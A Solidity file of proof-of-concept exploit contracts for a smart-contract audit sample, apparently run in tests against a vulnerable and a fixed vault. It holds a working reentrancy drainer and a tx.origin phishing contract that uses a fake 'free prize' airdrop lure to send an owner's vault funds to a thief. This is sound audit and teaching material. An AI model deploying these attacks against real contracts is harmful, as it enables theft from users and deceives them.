// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @title Exploit contracts for the audit sample.
/// @notice These contracts are the proofs-of-concept referenced in
///         AUDIT-REPORT.md. They run against BOTH vaults in the test suite:
///         every attack succeeds on VulnerableVault and fails on FixedVault.
///         Educational use only.

interface IVault {
    function deposit(uint256 amount) external payable;
    function withdraw() external;
    function adminRescue(address payable to) external;
}

/// @notice F-01 proof of concept: classic reentrancy (the DAO pattern).
///         Deposits a stake, withdraws, and re-enters withdraw() from the
///         receive() hook while the vault still shows the full balance.
contract ReentrancyAttacker {
    IVault public vault;
    uint256 public stake;

    constructor(address _vault) {
        vault = IVault(_vault);
    }

    function attack() external payable {
        require(msg.value > 0, "need a stake");
        stake = msg.value;
        vault.deposit{value: msg.value}(msg.value);
        vault.withdraw();
    }

    receive() external payable {
        // Keep re-entering while the vault still holds at least one stake.
        // Low-level call: against FixedVault the re-entry reverts (guard +
        // balance already zeroed); ignoring the result lets the legitimate
        // outer withdraw complete so the test can measure exactly what the
        // attacker walked away with.
        if (stake > 0 && address(vault).balance >= stake) {
            (bool ok, ) = address(vault).call(
                abi.encodeWithSignature("withdraw()")
            );
            ok; // result intentionally ignored — see note above
        }
    }
}

/// @notice F-04 proof of concept: tx.origin phishing. The vault owner is
///         lured into calling claimAirdrop() ("free prize"). Inside the same
///         transaction this contract calls the vault's admin function; on
///         VulnerableVault, tx.origin is still the owner, so the check passes
///         and the vault is drained to the thief. On FixedVault the caller
///         (this contract) is not the owner, so the call reverts.
contract PhishingAttacker {
    IVault public vault;
    address payable public thief;

    constructor(address _vault, address payable _thief) {
        vault = IVault(_vault);
        thief = _thief;
    }

    function claimAirdrop() external {
        vault.adminRescue(thief);
    }
}
